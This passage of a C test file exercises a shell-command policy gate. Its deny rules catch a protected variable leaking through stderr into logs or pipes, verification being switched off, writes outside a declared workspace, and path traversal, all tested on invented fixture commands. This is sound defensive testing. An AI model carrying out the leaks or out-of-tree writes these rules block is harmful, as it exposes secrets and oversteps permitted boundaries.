  sg_effect_rule_t proved = rule;
  proved.id = 4911;
  proved.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &proved, 1) == SG_OK);
  check_source_fields(gate, uncertain, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, mixed, buffer, bytes, SG_EFFECT_MATCH, 4911);
  sg_effect_rule_t literal = rule;
  literal.id = 4912;
  literal.first.kind = SG_EFFECT_COMMAND_ARG_TAIL_SOURCE_LITERAL;
  literal.first.protected_parameter = NULL;
  literal.first.protected_parameter_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &literal, 1) == SG_OK);
  check_source_fields(gate, "origin_fixture -- first 'literal code'", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, uncertain, buffer, bytes, SG_EFFECT_UNKNOWN, 4912);
  check_source_fields(gate, mixed, buffer, bytes, SG_EFFECT_UNKNOWN, 4912);
  check_source_fields(gate, "origin_fixture -- ''", buffer, bytes,
                      SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, "origin_fixture -- $ERASE literal $ERASE", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, "origin_fixture -- $ERASE", buffer, bytes,
                      SG_EFFECT_UNKNOWN, 4912);
  check_source_fields(gate, "origin_fixture -- $PAIR", buffer, bytes,
                      SG_EFFECT_UNKNOWN, 4912);
  model.argument = 3; /* Start within a token contributing two fields. */
  CHECK(sg_gate_set_effect_rules(gate, &literal, 1) == SG_OK);
  check_source_fields(gate, "origin_fixture -- $PAIR end", buffer, bytes,
                      SG_EFFECT_UNKNOWN, 4912);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate, "origin_fixture -- $PAIR \"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_MATCH, 4910);
  sg_effect_operand_model_t invalid_model = model;
  sg_effect_rule_t invalid = rule;
  invalid.first.operand_model = &invalid_model;
  invalid_model.from_end = true;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid_model.from_end = false;
  invalid_model.operand_prefix =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("--label=");
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid_model.operand_prefix = (sg_effect_operand_bytes_t){0};
  invalid.first.protected_parameter = "not-a-name";
  invalid.first.protected_parameter_length = sizeof("not-a-name") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_source_fields(gate, "origin_fixture -- $PAIR \"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_MATCH, 4910);
  model.argument = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate,
                      "false && origin_fixture -- first \"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "false || origin_fixture -- first \"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_MATCH, 4910);
  /* Moving the logical start must invalidate the suffix mask even for the
   * same command and parser tokens. The selected expansions have different
   * widths from their source words. */
  sg_effect_operand_model_t later = model;
  later.argument = 3;
  sg_effect_rule_t rows[] = {rule, rule};
  rows[0].first.operand_model = &later;
  rows[0].id = 4909;
  CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
  check_source_fields(gate, "origin_fixture -- \"$PRIVATE_LABEL\" clear",
                      buffer, bytes, SG_EFFECT_MATCH, 4910);
  check_source_fields(gate, "origin_fixture -- clear \"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_MATCH, 4909);
  /* Distinct protected names prevent the whole-rule cache from supplying
   * the answer. Suffix selection and reference classification stay shared. */
  enum { NAME_COUNT = 5000 };
  sg_effect_rule_t *many = malloc(NAME_COUNT * sizeof *many);
  char (*names)[16] = malloc(NAME_COUNT * sizeof *names);
  CHECK(many && names);
  for (unsigned j = 0; j < NAME_COUNT; ++j) {
    int length = snprintf(names[j], sizeof names[j], "LABEL_%u", j);
    CHECK(length > 0 && (size_t)length < sizeof names[j]);
    many[j] = proved;
    many[j].id = 6000 + j;
    many[j].first.protected_parameter = names[j];
    many[j].first.protected_parameter_length = (size_t)length;
  }
  many[NAME_COUNT - 1u].first.protected_parameter = "PRIVATE_LABEL";
  many[NAME_COUNT - 1u].first.protected_parameter_length =
      sizeof("PRIVATE_LABEL") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, many, NAME_COUNT) == SG_OK);
  check_source_fields(gate,
                      "origin_fixture -- literal \"$OTHER_LABEL\" "
                      "\"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_MATCH, 6000 + NAME_COUNT - 1u);
  free(names);
  free(many);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(shape);
}

static void test_protected_diagnostic_origin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("diagnose_fixture --message *");
  add_command_pattern(commands, "diagnose_fixture --message * *");
  add_command_pattern(commands, "record_diagnostics");
  add_command_pattern(commands, "inspect_diagnostics");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *producer = command_policy("diagnose_fixture --message *");
  add_command_pattern(producer, "diagnose_fixture --message * *");
  st_policy_t *sink = command_policy("record_diagnostics");
  sg_effect_operand_model_t model = {
      .shape_policy = producer,
      .command = OPERAND_TEXT("diagnose_fixture"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 4872,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .join = SG_EFFECT_JOIN_OWNER,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_NO_PROTECTED_PARAMETER,
                .protected_parameter = "PRIVATE_LABEL",
                .protected_parameter_length = sizeof("PRIVATE_LABEL") - 1u,
                .operand_model = &model,
                .owner_policy = producer},
      .second = {.kind = SG_EFFECT_PIPE_STDERR_TO_STDIN, .peer_policy = sink},
  };
  const char routed[] =
      "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>&1 | record_diagnostics";
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t unknown =
      check(gate, routed, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4872);
  CHECK(unknown.first_edge < graph.edge_count);
  CHECK(graph.edges[unknown.first_edge].source_fd == 2 &&
        graph.edges[unknown.first_edge].target_fd == 0 &&
        graph.edges[unknown.first_edge].from == unknown.first_owner &&
        graph.edges[unknown.first_edge].to == unknown.second_owner);
  check(gate, "diagnose_fixture --message 'literal' 2>&1 | record_diagnostics",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "diagnose_fixture --message \"$PRIVATE_LABEL\" | record_diagnostics",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>log | "
        "record_diagnostics",
        SG_EFFECT_NO_MATCH, 0, 0);

  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_origin_fixture, NULL) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(256);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  check_source_fields(gate, routed, buffer, bytes, SG_EFFECT_MATCH, 4872);
  check_source_fields(gate,
                      "diagnose_fixture --message \"prefix:${PRIVATE_LABEL}\" "
                      "2>&1 | record_diagnostics",
                      buffer, bytes, SG_EFFECT_MATCH, 4872);
  check_source_fields(gate,
                      "diagnose_fixture --message \"prefix:${PRIVATE_LABEL}\" "
                      "| record_diagnostics",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "diagnose_fixture --message \"${PRIVATE_LABEL}\" |& "
                      "record_diagnostics",
                      buffer, bytes, SG_EFFECT_MATCH, 4872);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$OTHER_LABEL\" 2>&1 | "
                      "record_diagnostics",
                      buffer, bytes, SG_EFFECT_UNKNOWN, 4872);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>&1 | "
                      "inspect_diagnostics; diagnose_fixture --message literal "
                      "2>&1 | record_diagnostics",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "diagnose_fixture --message '$PRIVATE_LABEL' 2>&1 | "
                      "record_diagnostics",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);

  check_source_fields(
      gate,
      "diagnose_fixture --message --message=\"${PRIVATE_LABEL}\" "
      "2>&1 | record_diagnostics",
      buffer, bytes, SG_EFFECT_MATCH, 4872);
  check_source_fields(
      gate,
      "diagnose_fixture --message --message=\"${PRIVATE_LABEL}\" "
      "| record_diagnostics",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  sg_effect_rule_t invalid = rule;
  invalid.second.kind = SG_EFFECT_PIPE_STDOUT_TO_STDIN;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.peer_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_source_fields(gate, routed, buffer, bytes, SG_EFFECT_MATCH, 4872);

  /* The same route and shape may declare a wider diagnostic suffix.
   * The original single-field selector still ignores the later word. */
  const char trailing[] =
      "diagnose_fixture --message literal \"$PRIVATE_LABEL\" |& "
      "record_diagnostics";
  check_source_fields(gate, trailing, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  sg_effect_rule_t tail = rule;
  tail.first.kind = SG_EFFECT_COMMAND_ARG_TAIL_NO_PROTECTED_PARAMETER;
  tail.id = 4914;
  CHECK(sg_gate_set_effect_rules(gate, &tail, 1) == SG_OK);
  check_source_fields(gate, trailing, buffer, bytes, SG_EFFECT_MATCH, 4914);
  check_source_fields(gate,
                      "diagnose_fixture --message literal \"$PRIVATE_LABEL\" | "
                      "record_diagnostics",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(
      gate,
      "diagnose_fixture --message literal \"$PRIVATE_LABEL\" |& "
      "inspect_diagnostics",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  sg_effect_rule_t file = rule;
  file.id = 4915;
  file.second = (sg_effect_clause_t){.kind = SG_EFFECT_STDERR_FILE_ROUTE,
                                     .path = "/project/log",
                                     .path_length = sizeof("/project/log") - 1};
  CHECK(sg_gate_set_effect_rules(gate, &file, 1) == SG_OK);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>log",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  CHECK(result.effect.second_owner == UINT32_MAX);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>>log",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" >log 2>&1",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  /* A later open can fail while the earlier stderr route is live.
   * A copy from conventional stdout has no such second file-open lane. */
  check_source_fields(
      gate, "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>log 2>other",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate, "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>log 2>&1", buffer,
      bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" >log",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, "diagnose_fixture --message \"$OTHER_LABEL\" 2>log",
                      buffer, bytes, SG_EFFECT_UNKNOWN, 4915);
  check_source_fields(gate, "diagnose_fixture --message literal 2>log", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);
  sg_effect_rule_t inherited = file;
  inherited.id = 4916;
  inherited.second =
      (sg_effect_clause_t){.kind = SG_EFFECT_STDERR_INHERITED_ROUTE};
  CHECK(sg_gate_set_effect_rules(gate, &inherited, 1) == SG_OK);
  check_source_fields(gate, "diagnose_fixture --message \"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_MATCH, 4916);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>&1",
                      buffer, bytes, SG_EFFECT_MATCH, 4916);
  /* A failed open can diagnose through inherited stderr before it
   * replaces that descriptor. A prior close removes this route. */
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>log",
                      buffer, bytes, SG_EFFECT_MATCH, 4916);
  check_source_fields(
      gate, "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>&- 2>log", buffer,
      bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" 2>&-",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "diagnose_fixture --message \"$PRIVATE_LABEL\" |& "
                      "record_diagnostics",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate, "diagnose_fixture --message \"$OTHER_LABEL\"",
                      buffer, bytes, SG_EFFECT_UNKNOWN, 4916);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(sink);
  st_policy_free(producer);
  st_policy_free(commands);
}

static void test_declared_verification_setting_fallback(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *plain = command_policy("verify_fixture peer");
  st_policy_t *with_options = command_policy("verify_fixture peer *");
  add_command_pattern(with_options, "verify_fixture peer * *");
  st_policy_t *commands = command_policy("export *");
  CHECK(sg_gate_add_policy_borrowed(gate, plain, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, with_options, SG_VERDICT_ALLOW) ==
        SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  /* The synthetic client's form contract is policy data. In option-bearing
   * calls the final explicit setting wins; only the separately recognized
   * no-option form consults the command-local default. Neither command
   * admission nor a known default proves a different option grammar. */
  st_policy_t *setting_shape =
      command_policy("verify_fixture peer --verify=on");
  add_command_pattern(setting_shape, "verify_fixture peer --verify=off");
  add_command_pattern(setting_shape, "verify_fixture peer --verify=");
  add_command_pattern(setting_shape,
                      "verify_fixture peer --verify=off --verify=on");
  add_command_pattern(setting_shape,
                      "verify_fixture peer --verify=on --verify=off");
  sg_effect_operand_model_t model = {
      .shape_policy = setting_shape,
      .command = OPERAND_TEXT("verify_fixture"),
      .argument = 2,
      .operand_prefix = OPERAND_TEXT("--verify="),
  };
  sg_effect_rule_t rules[] = {
      {
          .id = 4880,
          .action = SG_EFFECT_REQUIRE,
          .outcome = SG_VERDICT_DENY,
          .first = {.kind = SG_EFFECT_COMMAND_LAST_SETTING_IS,
                    .owner_policy = with_options,
                    .operand_model = &model,
                    .setting_value = "on",
                    .setting_value_length = sizeof("on") - 1u},
      },
      {
          .id = 4881,
          .action = SG_EFFECT_REQUIRE,
          .outcome = SG_VERDICT_DENY,
          .first = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                    .owner_policy = plain,
                    .environment_assignment = "VERIFY_DEFAULT=on",
                    .environment_assignment_length =
                        sizeof("VERIFY_DEFAULT=on") - 1u},
      },
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  static const struct {
    const char *prefix;
    sg_effect_status_t default_status;
  } defaults[] = {
      {"", SG_EFFECT_UNKNOWN},
      {"VERIFY_DEFAULT=on ", SG_EFFECT_NO_MATCH},
      {"VERIFY_DEFAULT=off ", SG_EFFECT_MATCH},
      {"VERIFY_DEFAULT= ", SG_EFFECT_MATCH},
      {"VERIFY_DEFAULT=$mode ", SG_EFFECT_UNKNOWN},
      {"VERIFY_DEFAULT=off VERIFY_DEFAULT=on ", SG_EFFECT_NO_MATCH},
      {"VERIFY_DEFAULT=on VERIFY_DEFAULT=off ", SG_EFFECT_MATCH},
  };
  static const struct {
    const char *tail;
    sg_effect_status_t option_status;
  } forms[] = {
      {"", SG_EFFECT_NO_MATCH},
      {" --verify=on", SG_EFFECT_NO_MATCH},
      {" --verify=off", SG_EFFECT_MATCH},
      {" --verify=off --verify=on", SG_EFFECT_NO_MATCH},
      {" --verify=on --verify=off", SG_EFFECT_MATCH},
      {" --verify=", SG_EFFECT_UNKNOWN},
      {" --config=local", SG_EFFECT_UNKNOWN},
      {" -- --verify=on", SG_EFFECT_UNKNOWN},
  };
  for (size_t i = 0; i < sizeof defaults / sizeof *defaults; ++i) {
    for (size_t j = 0; j < sizeof forms / sizeof *forms; ++j) {
      char source[128];
      int len = snprintf(source, sizeof source, "%sverify_fixture peer%s",
                         defaults[i].prefix, forms[j].tail);
      CHECK(len > 0 && (size_t)len < sizeof source);
      sg_effect_status_t expected =
          j ? forms[j].option_status : defaults[i].default_status;
      uint64_t id = expected == SG_EFFECT_NO_MATCH ? 0 : rules[j ? 0 : 1].id;
      check(gate, source, expected,
            expected == SG_EFFECT_NO_MATCH ? 0 : SG_VERDICT_DENY, id);
      if (expected == SG_EFFECT_NO_MATCH)
        CHECK(result.verdict == SG_VERDICT_ALLOW);
      else
        CHECK(sg_result_deciding_policy(&result).effect_rule_id == id);
    }
  }
  check(gate, "export VERIFY_DEFAULT=on && verify_fixture peer",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4881);

  field_resolution_t fields = {.argv = "11:--verify=on,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  const char expanded[] = "VERIFY_DEFAULT=off verify_fixture peer $fields";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  fields.argv = "";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_MATCH, 4881);
  fields.argv = "14:--config=local,";
  check_source_fields(gate, "VERIFY_DEFAULT=on verify_fixture peer $fields",
                      buffer, bytes, SG_EFFECT_UNKNOWN, 4880);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(setting_shape);
  st_policy_free(commands);
  st_policy_free(with_options);
  st_policy_free(plain);
}

static void test_declared_workspace_output_set(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("write_job_set * *");
  add_command_pattern(owner, "write_job_set * * *");
  add_command_pattern(owner, "write_job_set * * * *");
  st_policy_t *commands = command_policy("false");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *shape = command_policy("write_job_set --workspace jobs/alpha");
  add_command_pattern(shape, "write_job_set --workspace jobs/alpha *");
  add_command_pattern(shape, "write_job_set --workspace jobs/alpha * *");
  add_command_pattern(shape, "write_job_set --workspace jobs/beta * *");
  add_command_pattern(shape, "write_job_set --workspace / *");
  add_command_pattern(shape, "write_job_set --workspace jobs/../alpha *");
  sg_effect_operand_model_t root = {.shape_policy = shape,
                                    .command = OPERAND_TEXT("write_job_set"),
                                    .argument = 2};
  sg_effect_operand_model_t targets = root;
  targets.argument = 3;
  sg_effect_rule_t rule = {
      .id = 4879,
      .action = SG_EFFECT_REQUIRE_FILE_OPERAND_BELOW_ROOT,
      .outcome = SG_VERDICT_DENY,
      .join = SG_EFFECT_JOIN_OPERANDS,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_TAIL,
                .owner_policy = owner,
                .operand_model = &targets},
      .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = owner,
                 .operand_model = &root},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "write_job_set --workspace jobs/alpha jobs/alpha/a jobs/alpha/b; "
        "write_job_set --workspace jobs/beta jobs/beta/c /project/jobs/beta/d",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t wrong_job = check(
      gate,
      "write_job_set --workspace jobs/alpha jobs/alpha/a jobs/alpha/b; "
      "write_job_set --workspace jobs/beta jobs/beta/c /project/jobs/alpha/d",
      SG_EFFECT_MATCH, SG_VERDICT_DENY, 4879);
  CHECK(wrong_job.first_owner == wrong_job.second_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4879);
  check(gate, "write_job_set --workspace jobs/alpha jobs/alpha-other/a",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4879);
  check(gate, "write_job_set --workspace jobs/alpha jobs//alpha/.",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4879);
  check(gate, "write_job_set --workspace / /project/jobs/alpha/a",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "write_job_set --workspace jobs/alpha", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4879);
  check(gate, "write_job_set --workspace jobs/../alpha jobs/alpha/a",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4879);
  check(gate, "write_job_set --workspace jobs/alpha '' jobs/alpha/a",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4879);
  check(gate, "write_job_set --workspace jobs/alpha '' jobs/beta/a",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4879);
  check(gate, "write_job_set --workspace jobs/gamma jobs/gamma/a",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4879);
  check(gate, "false && write_job_set --workspace jobs/alpha jobs/beta/a",
        SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_operand_model_t bad_root = root;
  sg_effect_rule_t invalid = rule;
  invalid.second.operand_model = &bad_root;
  bad_root.argument = 1;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  bad_root = root;
  bad_root.from_end = true;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  bad_root = root;
  bad_root.shape_policy = owner;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);

  field_resolution_t fields = {
      .argv = "10:jobs/alpha,12:jobs/alpha/a,12:jobs/alpha/b,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  const char expanded[] = "write_job_set --workspace $fields";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.argv = "9:jobs/beta,11:jobs/beta/a,12:jobs/alpha/b,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_MATCH, 4879);
  fields.argv = "10:jobs/alpha,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_UNKNOWN, 4879);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_declared_traversal_roots(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("prune_fixture --");
  add_command_pattern(owner, "prune_fixture * *");
  add_command_pattern(owner, "prune_fixture * * *");
  add_command_pattern(owner, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  /* The fixture models only invocation forms whose tail is all targets. */
  st_policy_t *shape = command_policy("prune_fixture --");
  add_command_pattern(shape, "prune_fixture -- *");
  add_command_pattern(shape, "prune_fixture -- * *");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("prune_fixture"),
      .argument = 2,
  };
  char root[] = "/project/jobs";
  sg_effect_rule_t rule = {
      .id = 4876,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_PATH_TAIL_IN_TREE,
                .path = root,
                .path_length = sizeof(root) - 1u,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  root[9] = 'x'; /* Installation owns the lexical root text. */
  check(gate, "prune_fixture -- jobs /project/jobs//./b", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "prune_fixture -- 'jobs/a folder' jobs/b/", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "prune_fixture -- jobs/a jobs-archive/b", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4876);
  check(gate, "prune_fixture -- /tmp/a jobs/b", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4876);
  check(gate, "prune_fixture -- jobs/alias/../a jobs/b", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4876);
  check(gate, "prune_fixture -- jobs/alias/../a /tmp/b", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4876);
  check(gate, "prune_fixture -- '' jobs/b", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4876);
  check(gate, "prune_fixture --", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4876);
  check(gate, "prune_fixture --config jobs/a", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4876);
  check(gate, "prune_fixture -- \"$fields\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4876);
  check(gate, "false && prune_fixture -- /tmp/a", SG_EFFECT_NO_MATCH, 0, 0);

  root[9] = 'j';
  sg_effect_rule_t rows[] = {rule, rule};
  rows[1].id = 4877;
  rows[1].first.path = "/project/jobs/b";
  rows[1].first.path_length = sizeof("/project/jobs/b") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
  check(gate, "prune_fixture -- jobs/a jobs/b", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4877);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4877);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t invalid = rule;
  invalid.first.path = "/project/../jobs";
  invalid.first.path_length = sizeof("/project/../jobs") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  model.from_end = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);

  field_resolution_t fields = {.argv = "6:jobs/a,6:jobs/b,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  const char expanded[] = "prune_fixture -- $fields";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.argv = "6:jobs/a,6:/tmp/b,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_MATCH, 4876);
  fields.argv = "0:,6:jobs/b,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_UNKNOWN, 4876);
  fields.argv = "";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_UNKNOWN, 4876);
  const char binary[] = "8:jobs/a\0x,";
  fields.argv = binary;
  fields.binary_length = sizeof(binary) - 1u;
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_UNKNOWN, 4876);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_approved_executable_request(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("/toolchain/bin/worker");
  const char *selected[] = {
      "/toolchain/bin//./worker",
      "worker",
      "./worker",
      "/toolchain/binary/worker",
      "/toolchain/bin",
      "/toolchain/bin/worker/",
      "/toolchain/bin/worker/.",
      "/toolchain/bin/alias/../worker",
      "command *",
      "command -p *",
      "command -v *",
      "builtin *",
      "exec *",
  };
  for (size_t j = 0; j < sizeof selected / sizeof *selected; ++j)
    add_command_pattern(owner, selected[j]);
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4873,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_EXECUTABLE_REQUEST_IN_TREE,
                .path = "/toolchain/bin",
                .path_length = sizeof("/toolchain/bin") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "/toolchain/bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
